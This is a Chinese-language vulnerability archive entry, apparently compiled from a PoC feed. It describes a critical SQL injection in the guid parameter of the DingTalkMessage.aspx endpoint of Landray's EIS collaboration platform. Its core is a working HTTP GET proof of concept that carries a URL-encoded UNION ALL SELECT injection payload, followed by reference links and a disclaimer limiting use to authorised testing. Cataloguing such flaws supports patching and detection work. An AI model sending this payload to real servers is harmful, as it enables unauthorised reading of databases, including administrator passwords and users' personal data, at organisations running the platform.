---
title: 蓝凌-EIS智慧协同平台 /third/DingTalk/Pages/DingTalkMessage.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/TOurpG1a-1s5hlCMuJDz4TIGdRT7_Zpj5_yateHw1ZDxSSayU3HMEzmSJ0cNXGJhcN1HypUEQjI1qUuKu8ily2hGwbztQnYK6AL4ug04fQ_-i4zPjB549PO34DphgI_qTxdOH1YrmqC-BKs
references:
- https://blog.csdn.net/WuYSec/article/details/139592616
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://cn-sec.com/archives/3899405.html
- https://starmap.dbappsecurity.com.cn/info/6250
---

# 蓝凌-EIS智慧协同平台 /third/DingTalk/Pages/DingTalkMessage.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TOurpG1a-1s5hlCMuJDz4TIGdRT7_Zpj5_yateHw1ZDxSSayU3HMEzmSJ0cNXGJhcN1HypUEQjI1qUuKu8ily2hGwbztQnYK6AL4ug04fQ_-i4zPjB549PO34DphgI_qTxdOH1YrmqC-BKs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协同平台是深圳市蓝凌软件股份有限公司推出的一款企业级智慧协同办公平台，集成了流程管理、知识管理、协同办公等多种功能，广泛应用于政府、金融、制造等多个行业。该平台 /third/DingTalk/Pages/DingTalkMessage.aspx 接口的 guid 参数存在SQL注入漏洞，攻击者可通过构造恶意的UNION查询语句，获取数据库中的敏感信息（如管理员密码、用户个人信息），甚至在高权限情况下进一步获取服务器权限。

## PoC

```http
GET /third/DingTalk/Pages/DingTalkMessage.aspx?redirectUrl=12&guid=550e8400-e29b-41d4-a716-446655440000%27%20UNION%20ALL%20SELECT%20CHAR%28113%29%2BCHAR%28106%29%2BCHAR%28106%29%2BCHAR%28107%29%2BCHAR%28113%29%2BISNULL%28CAST%28229944-8166%20AS%20VARCHAR%284000%29%29%2CCHAR%2832%29%29%2BCHAR%28113%29%2BCHAR%28112%29%2BCHAR%28106%29%2BCHAR%28113%29%2BCHAR%28113%29--%20Zald HTTP/1.1
```

独立文件：[`pocs/2026/2026_蓝凌-eis智慧协同平台-third-dingtalk-pages-dingtalkmessage-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_蓝凌-eis智慧协同平台-third-dingtalk-pages-dingtalkmessage-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://blog.csdn.net/WuYSec/article/details/139592616
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://cn-sec.com/archives/3899405.html
- https://starmap.dbappsecurity.com.cn/info/6250
